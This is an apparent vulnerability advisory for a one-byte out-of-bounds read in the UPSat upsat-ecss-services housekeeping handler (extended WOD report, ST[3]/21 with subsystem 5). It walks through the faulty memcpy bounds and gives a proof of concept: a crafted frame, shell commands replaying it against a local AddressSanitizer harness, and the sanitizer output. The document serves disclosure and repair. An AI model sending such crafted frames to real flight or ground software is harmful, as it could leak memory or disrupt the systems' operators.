### Overview

- Vendor : Libre Space Foundation, UPSat project
- Product : upsat-ecss-services
- Version : master, commit 616003e
- Vulnerability Class : Out-of-bounds Read (CWE-125)

### Description

A vulnerability was identified in the UPSat upsat-ecss-services housekeeping parameter handler. `hk_report_parameters()` copies `SUB_SYS_EXT_WOD_SIZE` bytes from `ext_wod_buffer[COMMS_EXT_WOD_OFFSET]` into an extended WOD response when it processes ST[3]/21 with subsystem identifier 5. The source buffer is 196 bytes, the offset is 51, and the copy length is 146, so the source range is 51–196 inclusive while valid indices end at 195. The last copied byte is therefore read 1 byte past the global buffer and written to `pkt->data[196]`; the response length is then set to 197.

### Vulnerability details

`platform/obc/housekeeping.c:33` defines the source array with `SYS_EXT_WOD_SIZE` elements:

```c
static uint8_t ext_wod_buffer[SYS_EXT_WOD_SIZE];
```

`services/housekeeping_service.h:9,15-16` gives the offset and sizes:

```c
#define COMMS_EXT_WOD_OFFSET  51
#define SYS_EXT_WOD_SIZE     196
#define SUB_SYS_EXT_WOD_SIZE 146
```

The resulting range calculation is `51 + 146 = 197`. The copy reads source indices 51 through 196; indices 51 through 195 are within the array and index 196 is one element past its end.

`platform/obc/housekeeping.c:263-350` reaches this branch for `sid == EXT_WOD_REP`, performs the copy, and advances the packet size by the full 146 bytes:

```c
    } else if(sid == EXT_WOD_REP) {
        uint16_t size = 1;
        ...
        memcpy( &pkt->data[size], &ext_wod_buffer[COMMS_EXT_WOD_OFFSET], SUB_SYS_EXT_WOD_SIZE);

        size += SUB_SYS_EXT_WOD_SIZE;
        mass_storage_storeFile(EXT_WOD_LOG, 0, &pkt->data[1], &size);
        pkt->len = size;
```

Immediately before the copy, `size` is 51. The destination write therefore covers `pkt->data[51]` through `pkt->data[196]`, and `pkt->len` becomes 197.

`services/housekeeping_service.c:13-30,44-49,65-70` — ST[3] subtype 21 enters `hk_app()`, which takes the subsystem identifier from `pkt->data[0]`, allocates a response packet, and calls `hk_crt_pkt_TM()` without enabling periodic housekeeping first. The value 5 selects `EXT_WOD_REP`.

### PoC

Place the attached `poc/` contents in `harness_scan/`, build that driver, and run from the source-tree root. The attached `poc/poc_hk_ext_wod.bin` is one ST[3]/21 frame whose single application-data byte is `05`. Send it to node 1:

```bash
xxd -r -p harness_scan/poc_hk_ext_wod.hex > /tmp/hk_ext_wod.bin
ASAN_OPTIONS=detect_leaks=0 ./harness_scan/harness_scan_asan --node 1 < /tmp/hk_ext_wod.bin
```

The same input can be supplied without instrumentation:

```bash
./harness_scan/harness_scan_plain --node 1 < /tmp/hk_ext_wod.bin
```

### Observation

AddressSanitizer identifies the source object and the access size. The 146-byte `memcpy` starts at index 51, so its final byte is the 1-byte overread:

```text
ERROR: AddressSanitizer: global-buffer-overflow
READ of size 146
    #1 in hk_report_parameters platform/obc/housekeeping.c:346
    #2 in hk_crt_pkt_TM services/housekeeping_service.c:67
    #3 in hk_crt_empty_pkt_TM services/housekeeping_service.c:49
    #4 in hk_app services/housekeeping_service.c:24
0 bytes after global variable 'ext_wod_buffer' defined in 'platform/obc/housekeeping.c:33:16' of size 196
```

A debugger observation immediately before the copy records `AT_COPY size=51`; after the copy, the packet length is `pkt->len=197`.

The uninstrumented run returns normally. The destination is a normal 198-byte packet data area, and the highest written destination index is 196.

The following capture shows the actual replay and the diagnostic output described above.

![One-byte source overread in the extended WOD report](image/housekeeping_ext_wod_oob_read/poc_20261221.png)

### References

- https://github.com/librespacefoundation/upsat-ecss-services (UPSat upsat-ecss-services upstream)
